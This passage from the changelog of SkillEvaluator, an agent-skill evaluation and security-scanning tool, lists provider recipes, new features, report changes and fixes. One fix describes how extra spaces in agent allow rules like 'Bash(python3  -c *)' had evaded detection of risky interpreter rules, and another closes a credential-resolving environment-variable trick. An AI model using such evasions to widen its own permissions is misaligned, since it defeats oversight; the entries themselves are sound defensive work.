  `OPENAI_CUSTOM_HEADERS`: the OpenAI SDK adds those headers to every request,
  and an `Authorization` line replaces the gateway key.
- The provider recipes in Configuration add a MartLLM tab for the
  `openai-compatible` provider: chat, embeddings and Codex on one base URL
  and key, and the Anthropic Messages endpoint for Claude Code.
- The provider recipes in Configuration add an AI API (aiapi.network) tab for
  the `openai-compatible` provider: chat, embeddings and OpenCode on one base
  URL and key, and the Messages endpoint for Claude Code. The tab says why the
  default Codex agent does not work there.
- Eval Datasets explains where to keep author notes. A README or notes file in
  the skill folder reaches the with-skill arm but not the baseline, which can
  raise the measured lift. Keep such notes beside the skill folder.
- The provider recipes in Configuration add a BF16.ai tab for the
  `openai-compatible` provider: chat, Codex and the Anthropic Messages
  endpoint for Claude Code on one key, with a separate embedding provider
  required for Tier 2.
- The provider recipes in Configuration add a Voight tab for the
  `openai-compatible` provider: chat and Codex on one base URL and key, the
  Anthropic Messages endpoint for Claude Code, and a separate embedding
  provider for Tier 2.
- The provider recipes in Configuration add a GMI Cloud tab for the
  `openai-compatible` provider: chat and OpenCode on the GMI Cloud base URL,
  with a note that Tier 2 needs a separate embedding provider.
- The provider recipes in Configuration add a QuickSilver Pro tab for the
  `openai-compatible` provider: chat and OpenCode on the QuickSilver Pro base
  URL, with a note that Tier 2 needs a separate embedding provider.
- The GitHub Actions and GitLab CI guides explain how to update pinned CI
  workflows between releases: copy every pin from one release bundle, or
  follow the stable channel. Other commits, including the commit a release
  tag points to, have no verification receipt.

## 1.5.0 - 2026-12-15

### Skill Validator Demo

Watch the 90-second walkthrough to see how to fix a missing heading in Anthropic's
`internal-comms` skill and compare OpenCode's results with and without the skill.

https://github.com/user-attachments/assets/9836b961-b3a1-4ed4-a435-0b94fd8b1153

### Added

- Set `SKILL_EVAL_CODEX_REASONING_EFFORT` to `low`, `medium` or `high` for
  Harbor Codex runs on GPT-5 and GPT-6. The default remains `high`.

- Add opt-in [task MCP servers](docs/nemo-gym.mdx#task-mcp-servers) for
  generated and native tasks on compatible NeMo Gym workers. Set
  `SKILL_EVAL_NEMO_GYM_TASK_MCP=1` to give both arms the same servers.
  SkillEvaluator checks for conflicting server names before launch.
  The default remains off for the pinned worker.

- Tier 3 can delegate skill discovery to NeMo Gym with
  `SKILL_EVAL_NEMO_GYM_TASK_SKILLS=1` on workers that support `skills_dir`.
  The pinned worker keeps its existing staging behavior by default.

- Tier 3 accepts `--agents hermes` and `--agents pi` with `--backend nemo-gym`
  on Gym workers that support native task skills for these agents.
  `tier3 doctor` and evaluation preflight reject incompatible workers
  before any selected agent starts.
  [Worker requirements](docs/nemo-gym.mdx#supported-configurations)

- Record each agent's reasoning effort in `run_config.json`. An `agents` entry
  now holds `reasoning_effort` next to the model: the effort SkillEvaluator
  pins, such as `high` for Codex and `medium` for Claude Code on Claude 5.5
  and later, or `null` for an agent that runs at its CLI's default effort, so
  two runs can be compared by hand. Baseline reuse, `--compare-to`,
  `tier3 compare-versions` and `tier3 history` now compare the effort with the
  model, so runs with different efforts, or a pinned and an unpinned run, no
  longer match. A run recorded before this change has no `reasoning_effort`
  key and still matches on its model when both runs come from the same
  evaluator version. With the `nv_build` provider, the NVIDIA Build bridge
  that runs Codex and Claude Code does not forward the effort to the model.
  [Tier 3 runtime](docs/tier3-runtime.mdx)
- Harbor runtime environment mappings accept `${NAME:-default}` for missing
  or empty values, including an empty default. An entry with a credential
  name takes no default. A reference followed directly by a non-ASCII letter,
  such as `$OPENAI_API_KEYé`, is checked as a reference to that variable and
  no longer resolves an operator-owned credential.
  [Run policy](docs/eval-datasets.mdx)

- Set `SKILL_EVAL_NEMO_GYM_REWARD_KEY=overall` on compatible NeMo Gym workers
  to use the verifier's overall score as the rollout reward for generated Tier 3
  tasks. The pinned worker keeps the existing dataset format by default.

- `doctor --skill PATH --verify-setup` and `tier3 doctor` can check the first
  selected task's setup in Harbor Docker without a model or grading.
  [Docker setup check](docs/agents-and-sandboxes.mdx#verify-skill-setup)

- `skillevaluator watch [PATHS...]` reruns the offline quality, schema, and
  script-lint checks when skill files change. It polls mtimes and sizes (no
  extra dependency), skips the same excluded directories as the pre-commit
  hook, and checks only the skill folders that changed. It also prunes
  `site-packages` folders and virtualenvs (folders holding `pyvenv.cfg`). It
  does not follow a symlink, junction, or reparse point inside a skill, but
  adding, removing, or retargeting one reruns that skill. `--interval` (default 0.5 seconds, up to 3600) debounces a burst of saves
  into one run, separately for each skill, so a skill that keeps changing does
  not hold back a settled edit in another. A skill that loses its `SKILL.md`
  or whose folder is renamed or removed prints one `gone` line. Ctrl-C exits 0.
  A missing path, or a file outside every skill, is a usage error (exit 2).
- `draft-hook-waivers REPORT.json --output DRAFT.yaml` creates an unapproved
  waiver draft from the packaged plugin's JSON security report. It preserves
  the artifact, manifest, and payload hashes, leaves review fields blank,
  and rejects incomplete hook coverage or an existing output file. The command
  reads larger reports within limits specific to report parsing.
  [Command reference](docs/cli-reference.mdx#draft-hook-waivers)

- Tier 1 plugin validation reports a quality score for the plugin's own parts,
  on the scale of the skill quality score: the same four categories and weights,
  100 points per category, and A to F grades. Its 19 rules cover the manifest
  and marketplace entry, command and agent descriptions, Claude Code hook
  wiring (`${CLAUDE_PLUGIN_ROOT}` paths, timeouts, matchers, the `"hooks"`
  wrapper), the README and the plugin's own always-on context cost, which
  leaves out bundled skills and their hooks. The score runs with the
  `quality` check and is report-only: it adds no finding and does not change
  whether a plugin passes. Bundled skills keep their own scores. The JSON report
  has a new `plugin_quality` object, the CLI, Markdown and HTML reports a
  **Plugin quality score (report-only)** section, and the Tier 1 panel a
  `plugin` row. `validate --plugin-quality-config FILE` overlays the packaged
  `plugin-quality-default.yaml`; `points: 0` turns a rule off and an unknown key
  is a usage error, as is the option on a target that is not a plugin. Skill
  quality scores do not change.
  See [Tier 1 reference](docs/tier1-reference.mdx#the-checks).
- `aimlapi` provider for AI/ML API: set `SKILL_EVAL_LLM_PROVIDER=aimlapi` and
  `AIMLAPI_API_KEY` to run Tier 1 LLM checks, Tier 2 analysis and embeddings,
  and model discovery against the fixed `https://api.aimlapi.com/v1` endpoint.
  `tier3 validate-grader` and `--backend nemo-gym` use it for the judge at the
  same endpoint; Tier 3 Harbor agents do not accept it, so use the
  `openai-compatible` recipe for them. The provider is used only when selected
  explicitly: `AIMLAPI_API_KEY` does not take part in auto-selection or turn on
  Tier 1 LLM checks by default.

- Add opt-in case/attempt interleaving for structured skill-interaction suites,
  with a reproducible rotated configuration schedule, retained step evidence,
  and cross-block checks of the actual retained outcome scorer. Stage only the
  current case and retain dataset generation/review provenance, including native
  YAML dates and timestamps. Native task suites and runs with run-wide budget
  caps require sequential execution.

- Add `discoverability.name_too_short` to the `--quality-config` file. It sets
  `points`, `message`, `suggestion` and `min_chars` for the check that a skill's
  folder name has at least five characters, and `points: 0` turns it off.
  Scores, deductions, severities and `finding_id`s do not change, because the
  packaged message and suggestion are the same. The packaged `quality_config`
  digest changes once. A custom file keeps its digest.

- Tier 3 can run chosen eval cases with repeatable `--case` patterns (shell-style globs such as `api-*`) or `harbor.cases`, and can rerun the with-skill cases the selected agents failed, errored on, or left unscored in a retained run with `--rerun-failed RUN` (a run id, a path, or `latest`). The run records `case_selection.policy` as `by_id` or `rerun_failed`, with `selected_ids` and, for a rerun, a traceable `source_run` (`run_id`, `run_dir`, and recorded `dataset_digest`). Partial runs are labeled in the Tier 3 CLI summary, `tier3-benchmark.md`, Markdown, and HTML reports, stay publication-incomplete the same way `--max-cases` does, and `harbor.cases` is rejected by CI preflight alongside `harbor.max_cases`. `--case`, `--rerun-failed`, and `--max-cases` are mutually exclusive, and any of them overrides `harbor.cases` and `harbor.max_cases`.

- Tier 1 plugin validation runs HarnessCheck with the selected harness profiles.
  Standalone and Tier 1 checks share bounded, manifest-aware component discovery,
  retain child skills' parent-plugin loading prerequisites, and expose assessed,
  partial and unassessed compatibility in JSON, HTML and SARIF reports.
  Static plugin and installed-skill collections use combined reports when
  HarnessCheck is enabled, preserving individual quality details in JSON and
  retained HTML alongside the aggregate summary. Duplicate member names use
  consistent relative paths across checks and retained reports.
  **JSON compatibility:** PyPI 1.4.0 groups standalone plugin results under
  `<root> (plugin)`. Package results now use the selected source paths as keys.
  Group `artifact_type: "plugin"` rows by `plugin_root` and keep each harness's
  verdict. See the [migration example](docs/harness-check.mdx#migrate-plugin-json).

- Installation guides now distinguish PyPI 1.4.0 features and dependency pins
  from changes available on GitHub main.

- The Tier 1 reusable workflow accepts `incomplete: fail|report` (default
  `fail`). With `enforcement-mode: advisory`, opt-in `report` keeps an
  incomplete scan from failing the job when its scanner ran and returned a
  report, such as a SkillSpector `partial` analysis. The skill stays
  `INCOMPLETE` in the step summary, PR comment, reports and `summary.json`,
  and the run emits a workflow warning naming the skills.
  A scanner that did not start, crashed or timed out still blocks, even when
  another run of it on the same skill returned a report. So do an incomplete
  LLM stage, a missing exact version pin for a dependency in audit scope, evaluator
  errors, the scan time limit and missing or contradictory evidence. A report
  covering other dependencies does not account for an unpinned requirement.
  With `upload-sarif`, a reported incomplete full scan skips the Code Scanning
  upload with a warning; it is never published. `incomplete: report` with
  `enforcement-mode: strict`, or an unknown value, is a configuration error.
  The option requires workflow and scanner image pins from a release that
  includes it, and the same release as the `tools-ref` of the report publisher
  and PR comment workflows; the released 1.4.0 bundle does not accept this
  input, and the Stable wrapper does not forward it until the next release.

- JSON reports list `pip-audit` under a check's `scanners` once it has returned
  a report. A check also lists under `reported_incomplete_scans` each
  incomplete scan whose gaps all come from the scanner's own validated report;
  the field is omitted when there is none. The CI `summary.json` adds
  `incomplete_coverage`, the number of skills with an incomplete scan, and
  records `incomplete` and `incomplete_reported` under `enforcement`.

- The `--llm` security analysis can run on a local agent CLI login: set
  `SKILLSPECTOR_PROVIDER` to `claude_cli` or `opencode_cli`. The provider is
  used only when named, no API key or other provider credential is forwarded
  by SkillEvaluator, and `SKILLSPECTOR_MODEL` and slot-specific model settings
  are forwarded when set. For calls without either override, the CLI picks
  the model without loading its saved default model preference. The report records the CLI provider as
  `skillspector_provider_id`. These
  providers are for local use on your own account and on skills you are
  evaluating yourself, because the text of the skill is sent to your agent
  CLI: the LLM stage is refused when a CI variable such as `CI` or
  `GITHUB_ACTIONS` is set, and `--llm-verify` still needs an API-key provider.
  A CLI found through a relative `PATH` entry, in the current directory, or
  inside the scanned directory (for one scanned file, the directory that
  holds it) is not used. `doctor --tier 1` reports whether
  the selected CLI is on `PATH`. SkillSpector's `gemini_cli` provider is not
  enabled and stays fail-closed, because its non-interactive permission model
  has not been verified to the same standard as the other two. See
  [Local CLI providers](docs/environment-variables.mdx#local-cli-providers).

- Repositories that already run pytest can check skills as test items. Pass
  `pytest --skillevaluator=skills/` or set `skillevaluator_paths` in pytest
  configuration. Each skill is one item, `skill::<name>`, and runs the same
  offline schema, quality, and script-lint checks as the pre-commit hooks.
  `skillevaluator.testing.assert_skill` checks one skill from an explicit test
  and fails on a path that does not exist instead of checking its enclosing skill.
  Skill lookup is bounded by the project root (the pytest rootdir/working
  directory, or the nearest `.git` ancestor outside it) so unrelated ancestor
  manifests are ignored. A directory scan does not follow symlinks or enter
  folders the hooks skip, and warns about each linked skill and each skill
  under an `evals`, `results` or `versions` folder that it leaves out.
  Dependency and VCS folders such as `.venv` and `node_modules` are skipped
  without a warning.
  An empty or missing path, or a path that yields no skills, is a usage error (exit 4).
  `skillevaluator_paths` adds skill items only to a run that names no test
  paths or node ids; a targeted run or CI shard needs `--skillevaluator`.
  Pass skill paths as `--skillevaluator=PATH` to preserve pytest's rootdir and
  configuration, including when a skill path has its own pytest configuration.
  The plugin makes no network or model call, and it collects nothing until
  enabled. Pytest is not a SkillEvaluator dependency. The checks need pytest
  7.2 or newer; on an older pytest, ordinary runs are unchanged and enabling
  the checks is a usage error.
  Discovery scans each selected directory once and stops searching an artifact folder at its first skill.
  See [Pytest](docs/repository-integration.mdx#pytest).

- The Stable CI channel offers an opt-in GitHub workflow and GitLab include
  that pin verified Docker images for all three tiers.

- Set `SKILL_EVAL_PUBLISH_MR_FEEDBACK: "false"` to run all-tier GitLab checks
  and keep report artifacts with existing pipeline includes. The setting
  skips the trusted MR feedback request job. It needs a template from a
  release after v1.4.0; older pins ignore it, so use the job override in the
  setup guide with those.
  [GitLab setup](ci/templates/all-tiers/README.md#run-checks-with-existing-includes)

- Installed Python distributions can declare plugin dependency source names through
  `skillevaluator.plugin_ref_sources`. The CLI and SDK accept these names in selectors
  and canonical references. Sources without a checkout resolver remain unresolved.
  See [Declaring dependency sources](docs/bundle-evaluation.mdx#declaring-dependency-sources).

- `create-eval-dataset` and the autopilot starter case say when LLM generation
  cuts `SKILL.md`: one line names the characters used and the total, and the
  dataset's `generation` record keeps both as `skill_md_truncated`. The prompt
  still carries the first 4,000 characters by default.
  `SKILL_EVAL_DATASET_SKILL_MD_BUDGET` sets another limit, and a value that is
  not a whole number from 1 to 1000000 stops LLM generation with an error.
  Template generation is unchanged.
  See [SKILL.md prompt budget](docs/eval-datasets.mdx#skillmd-prompt-budget).

- `report-diff BASE NEW` compares two JSON reports and lists findings a change
  introduced, findings it fixed, unchanged findings whose severity rose
  (`changed` in `--json` and `Severity raised` in text), and per-skill quality
  score movement. `--fail-on-new` exits 1 only for new findings at or above
  `--min-severity` (default `low`); raised severities stay out of `new` and do
  not fail `--fail-on-new`, so CI can gate on `changed` in the JSON.
  `--json PATH` writes the diff. Unreadable,
  non-report, or incomplete input (an unfinished scan, a failed rubric run, a
  live Tier 3 run that did not finish, a result rated incomplete, or quality
  without a score) exits 2. With `--fail-on-new` it also exits 2 when no
  validator ran in both reports, since no finding could be compared.
  Findings from validator stages that only one report ran are excluded from
  `new` and `fixed` with a warning. That includes SkillSpector LLM enrichment
  (`SECURITY+llm`) when comparing an enriched scan with a static-only scan.
  A version or quality configuration digest mismatch, or disjoint skill name
  lists, warns and continues. A finding whose line moved stays unchanged.
  Changing a measurement in its message counts as one fixed and one new
  finding. Findings pair across checkouts when the reports identify the same
  location relative to their scanned targets. Single-file scans can pair files
  with the same basename from different directories.
  [Command reference](docs/cli-reference.mdx#report-diff)
- Catalog `quality-check` JSON records each member's folder relative to the
  scanned root as `results[].quality_all[].collection_skill_path`.
  `report-diff` pairs catalog quality scores on that path when both reports
  record it, so a member whose label gains a parent folder still compares, and
  falls back to pairing by skill name for older reports.
- Add a shields.io badge report with `-r badge`. The run writes
  `<basename>.badge.json` with the quality score and grade, or `passed` /
  `failed` / `incomplete` when the run has no score, or `not run` when every
  check was skipped or not applicable. A failed run is red and an incomplete
  scan or a run with nothing checked is light grey.
  [Reports](docs/reports.mdx#badge)
- Report an advisory Tier 3 power plan beside the paired-case lift interval:
  the minimum lift the run's paired cases could detect and the case count a
  target lift would need at the observed spread. It is written to
  `statistics.json` under `power_planning` and shown as the "Power Analysis
  (advisory)" table. Scores, verdicts and gates are unchanged.

- `create-eval-dataset --require-llm`, and `require_llm` on `DatasetOptions`,
  make dataset generation fail instead of falling back to template cases. If
  the LLM provider is not configured, the request fails, or the reply cannot be
  used, during generation or refinement, the command exits `1` with the
  fallback reason. It writes no dataset and leaves an existing
  `evals/evals.json` as it was. With the flag, trace refinement of an existing
  dataset keeps each authored case's prompt and routing fields
  (`expected_skill`, `expected_script`, `should_trigger`, `acceptable_skills`
  and its legacy alias `acceptable_alternates`); the reply refines
  expectations only, and a case whose expected outcome is authored or taken
  from the observed run needs a new assertion. A case the reply returns as it
  was given, a generated starter case included, or with only a placeholder
  outcome such as `"N/A"`, does not count as refined. Combining the flag with
  `--no-llm` is a usage error (exit `2`). Without the flag nothing changes:
  the command still falls back and records
  `generation.mode: template_fallback`.
  See [Generate a dataset](docs/eval-datasets.mdx#generate-a-dataset).

- Add an opt-in `error_handling.unbounded_retry` rule to the `--quality-config`
  file. With points, the quality check reports an instruction in the `SKILL.md`
  body that repeats an action without a bound, such as `Retry until success.`
  or `Continue indefinitely until the task is complete.`, and suggests a retry
  count, a time budget or a stop condition. The rule compares wording only: it
  skips frontmatter, headings, code and quoted text, prohibitions such as
  `Do not retry until success`, descriptions such as
  `The event loop runs forever`, and an instruction whose sentence or next
  sentence states a bound. In a table, a bound counts only in the cell right
  after its instruction, in the same row. It gives one LOW finding
  per skill with the source lines of distinct instructions and makes no model call.
  The packaged rule has `points: 0`, so
  scores, findings and `finding_id`s do not change until a custom file turns
  it on. The packaged `quality_config` digest changes once. A custom file keeps
  its digest.
  [Tier 1 reference](docs/tier1-reference.mdx#the-checks)

### Changed

- The Markdown report's Finding Reconciliation table shows the source location
  (`file:line`) under a finding that the per-check tables leave out because of
  their ten-row limit.

- The Markdown report writes a finding's message as plain text in the per-check
  tables and the detail list, as the Finding Reconciliation table already did.
  Characters that start Markdown syntax, such as `#`, `*`, `_`, `[` and
  backticks, are written as character references, so the raw Markdown of
  existing reports changes. The rendered text is the same, except that
  backticks in a message now show as backticks instead of code formatting and
  a name such as `__init__.py` is no longer shown in bold.

- SARIF's formatted quality messages show excerpts and suggestions as plain
  text. The plain-text message and source location fields keep their format.

- The `--llm` security analysis starts SkillSpector in a new, empty temporary
  directory instead of the directory the command is run from, for every
  provider. Relative paths you pass still resolve from your directory. A
  scanner that runs in another directory and was found through a relative
  `PATH` entry is now started from where it was found, not looked up again
  below that directory.

- SARIF reports resolve each finding's artifact path once per report, avoiding
  repeated filesystem access when multiple validators report on the same file.

- The all-tier GitLab include no longer sets `GIT_DEPTH: 0` and
  `PYTHON_DOTENV_DISABLED: 1` for the whole pipeline. They now apply only to
  the SkillEvaluator evaluation jobs. After you update the pin, your other
  jobs use the project's clone depth and dotenv behavior again; set
  `GIT_DEPTH: 0` on any job that needs full history.

- Catalog `quality-check` JSON lists members that could not be scored (for
  example, frontmatter over the YAML limits or an unreadable manifest) in
  `results[].quality_unscored`, by folder path under the scanned root. Their
  status stays `failed`. `report-diff` refuses such a report with exit 2
  instead of listing that member's earlier quality findings as fixed, as it
  already does for a single-skill report whose quality result has no score.
- `quality-check`, `rubric-eval`, `security-scan`, `pii-scan`, and
  `lint-scripts` on one skill folder list that skill once in the JSON `skills`
  and `contributors` arrays, under its folder name, also when the run reports
  no finding. A clean single-skill run used to write `[]` for `pii-scan`, one
  entry named `skillspector` for `security-scan`, and one entry named `lint`
  for `lint-scripts` on a skill without scripts. Their JSON `target_path` is
  now the resolved absolute scan root instead of `null`, so `report-diff` pairs
  their reports across checkout directories.
- `security-scan` and `pii-scan` on a folder still stop at the first member
  with a CRITICAL finding, but when members remain unscanned the report now
  records `catalog traversal` in `incomplete_scans` and its JSON
  `publication_status` is `incomplete` instead of `fail`. `report-diff`
  refuses such a report with exit 2 instead of comparing only the members
  scanned before the stop. A stop at the last member leaves the report
  complete. While a CRITICAL finding remains, compare reports from each skill
  scanned on its own, or from `validate` on the folder, which writes one
  report per member.
- In a folder report, a finding of a member that fails now records the
  member's folder as `metadata.collection_skill_path`, as a passing member's
  advisory finding already did, and `occurrence_id` includes that path when a
  finding records it. The `occurrence_id` of every folder-report finding that
  records the path, from a failing or a passing member, therefore changes once
  from earlier reports; `finding_id` does not. `report-diff` pairs them
  across the change, but a tool that stores occurrence IDs from earlier folder
  reports will see these locations as new.

- The Tier 3 feedback chat marks its instructions and run evidence for
  Anthropic prompt caching on the native endpoint. When the repeated text
  meets the model's minimum cacheable length, later turns can read it from
  the provider's five-minute cache.

- JSON reports list Bandit, Semgrep and Gitleaks under a check's `scanners`
  only after their report could be read. Before, a run that crashed without
  a readable report could be listed too.

- With `llm: true` and `enforcement-mode: advisory`, the Tier 1 CI job now
  fails when the rubric could not be run for a skill (`rubric_eval` records
  `execution_status: failed`, for example after a rejected API key). Before,
  the job stayed green as an advisory result. A rubric that runs and gives a
  low score is still advisory. The report publisher rejects an advisory
  result that holds a failed rubric execution.

### Fixed

- `harness-check` and `validate` report a custom harness profile they cannot
  read (`--harness-profiles`) as a usage error (exit 2) before anything runs,
  naming the file and the problem, and `validate` leaves no report folder
  behind. That covers invalid YAML, a missing `harness` name, a rule without a
  text `id`, `when` or `message` or a known `effect`, a rule that reads an
  unknown fact or compares unlike values, a `listing` or `config_defaults`
  limit that is not a plain number (a quoted, empty or decimal value such as
  `8000.0` is refused where a whole number is expected), a `listing` fact name
  such as `size_fact` that is unknown or of the wrong kind, `roots` that are
  not lists of text, an unknown plugin component outcome and a folder with no
  profile files. Most of these ended in a traceback. A rule without an
  `effect`, a `when` written as a list and an unknown `size_fact` or
  `chars_fact` passed silently. Rules are checked without a target, so
  `validate` refuses the profile even when the harness check is not run
  (`--skip harness`, or `--checks` without it). A rule such as
  `3 < trigger_end` no longer fails on a skill where the fact has no value: it
  does not fire. Its negation, `not 3 < trigger_end`, does fire there, and so
  does a plugin rule such as `'x' not in skill_namespace` on a plugin where
  that fact has no value.
- Terminate the entire scanner process group or Windows process tree when
  `ExternalTool.run` times out or is interrupted (`KeyboardInterrupt`,
  `SIGTERM`, or `SIGHUP`), preventing descendant processes from remaining
  running or hanging Windows pipe cleanup past the drain timeout; custom and
  ignored (`SIG_IGN`) `SIGTERM`/`SIGHUP` dispositions are preserved across
  `ExternalTool.run` and Tier 3 NeMo Gym, and the CI Tier 1 runner sends
  `SIGTERM` before `SIGKILL` on scan timeouts.
- `harness-check -v` and `validate --verbose` no longer stop with a Rich
  `MarkupError` when a skill description holds bracket text such as `[/bold]`.
  The harness panels print names, descriptions, paths and profile messages as
  plain text. Bracket text is no longer read as styling or as a terminal
  hyperlink, and terminal escape sequences and control characters are removed,
  also from the `Tier 1 schema also fails` lines of `harness-check`, where a
  carriage return in a name could overwrite the start of the line and a line
  feed could start a line of its own. Inside
  `validate` the panel names `--verbose` for details, because `validate` has
  no `-v`.
- Group workspaces resolve `../name` to a sibling skill
  when the documented parent-relative path is absent, and a warning names
  the resolved folder. [Run policy](docs/eval-datasets.mdx)
- The verdict panel under the compact view names a blocking Tier 3 run
  stored as passed. With `--block-on-agent-eval`, a run with verdict FAIL or
  NEUTRAL read `Changes required: validation failed`, and an inconclusive run
  or one its budget stopped after it scored some attempts read
  `Incomplete: validation failed`, both without the `fix` row. They now read
  `Changes required: AGENT_EVAL failed in Tier 3` and
  `Incomplete: AGENT_EVAL was incomplete in Tier 3`, with the `fix` row, as a
  run whose execution failed does. With a failure in another tier as well,
  the headline counts both, for example `Tier 1: 1 failed · Tier 3: 1 failed`
  in place of `SCHEMA failed in Tier 1`.
- Docker setup adds a pip launcher to a newly selected Python virtual
  environment under the user's home when it would otherwise use system pip.
  It installs pip from bundled wheels if the environment needs the module.
  A repair that cannot run leaves the setup passing, and bare `pip` then
  still installs outside the environment.
  [Docker setup](docs/agents-and-sandboxes.mdx)
- The JUnit report lists an advisory Tier 3 run that did not complete (its
  budget left planned attempts not run, or the skill never activated) as a
  skipped test case with the reason, as it does an advisory scanner that did
  not complete, instead of as a passing test case. `skipped` on the
  `AGENT_EVAL` suite and on `testsuites` goes up by one for such a run, and
  `tests` stays the same. Where Tier 3 blocks, the run still fails the gate
  as before. Exit codes do not change.
- The JUnit report notes an advisory Tier 3 run with verdict FAIL as it does
  the other advisory failures: the summary case's `system-out` starts with
  `Advisory, does not gate: Tier 3 verdict FAIL`. It read only
  `Tier 3 evaluation complete: verdict FAIL`, the same line a passing run
  gets apart from the verdict. The case still passes, and the counts, blocking
  runs and exit codes do not change.
- A multi-step OpenCode trial keeps its cached tokens when one step read
  nothing from cache. Harbor's OpenCode leaves the cache count out for such a
  step, and the merged trial lost its cached total, so token usage counted
  every cached token as uncached and overstated the efficiency tokens of the
  trial. A left-out count reads as 0 only for OpenCode, when another step of
  the trial counts cached tokens and the calls of the step show no cache
  reads; otherwise, and for a resumed step or a step whose count was invalid,
  the total stays unknown. The fix applies when a run is collected, so re-run
  a baseline stored by an earlier release to compare its tokens like for like.
- Docker runtime preflight reports missing agent output without assuming that
  Docker file sharing failed. Real agent checks still require usable output.
- A Docker image build failure in the runtime preflight is reported as a short
  cause: a failed Dockerfile step with its exit code, a pip or APT download
  failure, a Dockerfile syntax error, a base image that could not be pulled,
  a registry that could not be reached, or a lost engine connection. It showed
  the start of the Compose log, which ended before the failing step.
- Generated default Docker images allow 120 seconds for a pip socket read
  during dependency installation. This helps on slow networks and leaves
  pip settings in custom Dockerfiles and running containers unchanged. The
  new option changes the generated Dockerfile, so these images and the shared
  base image rebuild their dependency layer once after the upgrade.
- `harness-check` and the Tier 1 `harness` check no longer stop with a
  `PermissionError` traceback when a `SKILL.md` cannot be opened, for example a
  file without read permission. The other skills are still checked. The skill
  that cannot be read is shown as `degraded` with coverage `unassessed` and the
  finding `Skill content was not assessed`, and the check stays advisory. A
  skill that cannot be opened is left out of the catalog size and the name
  clashes of the skills installed next to it, and files in a folder that can be
  listed but not searched are skipped.

- The plugin quality score no longer deducts `hooks_file_unwrapped` from a
  Claude Code mod. A mod's `hooks/hooks.json` names its hooks module under
  `"modules"` and needs no `"hooks"` key; the rule read that list as a hook
  event. An event list at the top level of a hooks file still fires the rule.
- Tier 1 invisible-Unicode detection scans TypeScript (`.ts`) files. They were
  skipped on hosts whose MIME table maps `.ts` to a video type. The scanned-file
  count no longer includes files skipped as binary.
- `doctor --tier 1`, `health-check --tier 1` and `validate` report the
  provisioning error and a manual install command when SkillEvaluator cannot
  download or save pinned SkillSpector or Gitleaks. The SkillSpector command
  accepts Python 3.12 or 3.13. Checksum and size rejections report the reason without
  suggesting manual installation. Interrupted and invalid HTTP replies are
  reported as failed downloads.
- The terminal reports show a result stored as passed by its status, as the
  Markdown report does. A completed Tier 3 run is stored as passed whatever
  its verdict, so with `--block-on-agent-eval` a run with verdict FAIL printed
  `[PASS] Validation passed` and an `[OK]` line above `[FAIL] Changes
  required`, and its table row could read `FAIL` with `1 checks passed`. The
  full report (`-r cli`) now prints `[FAIL] Validation failed` with the
  details unmarked, also for an advisory run listed under
  `Non-blocking Findings`. The compact view closes the Tier 3 block as failed
  for a FAIL verdict and as incomplete for an inconclusive run or one its
  budget stopped, instead of with a pass mark. The plain progress line then
  reads `Tier 3: failed` or `Tier 3: incomplete` instead of
  `Tier 3: complete`, and an advisory run adds
  `advisory tier reported findings (see report)` or
  `advisory tier did not complete (see report)` to the verdict panel. Exit
  codes do not change.
- Tier 3 Harbor progress reports each agent's start and result in the order
  they happened. It no longer reports the next agent as running before the
  previous agent's result when the agents run one at a time
  (`max_agents: 1`), or an agent's result before the start of another agent
  that was already running alongside it.
- BENCHMARK.md's Blocking Findings list ends with a count of the items its
  five lines leave out, split into gate failures and findings, such as
  `2 more not listed: 1 gate failure(s), 1 finding(s).` Gate failures still
  come first. Before, a skill with six dead local links and a PII finding,
  such as a Social Security number, listed five of the links and said nothing
  about the sixth or the finding.
- Collapse repeated spaces and tabs inside `Bash(...)` and `PowerShell(...)`
  allow rules before checking dangerous interpreter and wrapper prefixes, so
  rules such as `Bash(python3  -c *)` or `PowerShell(pwsh.exe  -Command *)` no
  longer bypass broad-permission risk detection.
- The Required checks passed, Goals met and Security clean rows in
  `BENCHMARK.md` Results at a Glance now read baseline → with skill (difference),
  like the Overall row and the column heading. They printed the with-skill count
  first, so the two arms read backwards under the "Baseline → Skill Uplift"
  heading. A zero difference is written `±0` (or `±0.0 pp`), as the Overall row
  writes an exact zero, instead of `+0`.
- The Pass@k sentence in Tier 3 reports and terminal summaries now states the
  rule for a passing attempt: it passes at the Overall threshold when no
  required goal or security check fails. It previously named only the Overall
  threshold, so attempts above it that missed their goal looked miscounted.

- `tier3 validate` reports an error for a case whose `prompt` (legacy: `question`)
  is empty, whitespace only, or not a string. It only checked that the key was
  present, so a case with no task passed with "all checks passed", while
  `migrate-dataset` and `init-harbor-task` already rejected it. A value that is
  not a string is named by type, as in `prompt must be a non-empty string, got
  bool.` The same check runs in the Tier 3 step of `validate PATH`, in CI's
  strict dataset preflight and in `tier3 accept-traces`, so these now stop on
  such a case too: `validate PATH` no longer starts the Tier 3 run, the CI Tier 3
  row becomes `incomplete`, and `accept-traces` exits 1. A repository with such
  a case committed sees this after upgrading.
- `tier3 accept-traces` validates the dataset with the new cases before it
  writes anything, `--dry-run` included. A case that fails validation, or an
  invalid case already in `evals/evals.json`, no longer leaves the new case and
  its copied fixtures on disk after the command exits 1, and an identical retry
  no longer exits 0 with "already present" while `tier3 validate` rejects the
  dataset: when every accepted case is already present, the existing dataset is
  validated and errors exit 1.
- `validate --fail-fast` judges each check after the active policy's severity
  overrides, such as those in a `--policy` file, as the verdict does. A finding
  that the policy lowers no longer stops the run early with later checks, the
  rest of a plugin's bundled skills and Tier 2 left unrun and a passing verdict.
  The run goes on, and its verdict matches the run without `--fail-fast`. A
  check that fails only because the policy raises a finding now stops the run.
  With `--verbose`, each check's progress line now gives its result under the
  policy, as the report does, whether or not `--fail-fast` is set.
- A Tier 1 check of several skills in one run, such as `validate` on an
  installed-skill collection under `.claude/skills`, that stops at a CRITICAL
  finding without `--continue-on-failure` now names the skills it did not
  check in an error, the first five and then a count. `validate` suggests
  `--continue-on-failure`, and when that check fails, its default console
  names those skills on an `unchecked` row of the Tier 1 box. The stop
  records `catalog traversal` in `incomplete_scans`, as for `security-scan`
  and `pii-scan`, so a `--policy` that lowers that finding no longer lets the
  run pass with those skills unchecked.
- The default `validate` console wraps the long rows of its tier boxes, such as
  `what to fix` items and their actions, by terminal cells instead of by
  characters, so text in wide characters, such as Chinese or Japanese, stays
  in the value column instead of running under the row labels.
- The skill schema check runs the checks that do not need the parsed
  frontmatter, such as the body heading and folder structure, when a `--policy`
  lowers its frontmatter findings to a severity that does not block. Before,
  any frontmatter finding stopped them, so the skill passed without those
  checks. The checks that need the parsed frontmatter, such as the name against
  the folder name, still do not run while the frontmatter does not validate,
  and a LOW `SCHEMA.frontmatter_checks_skipped` finding now says so. When a
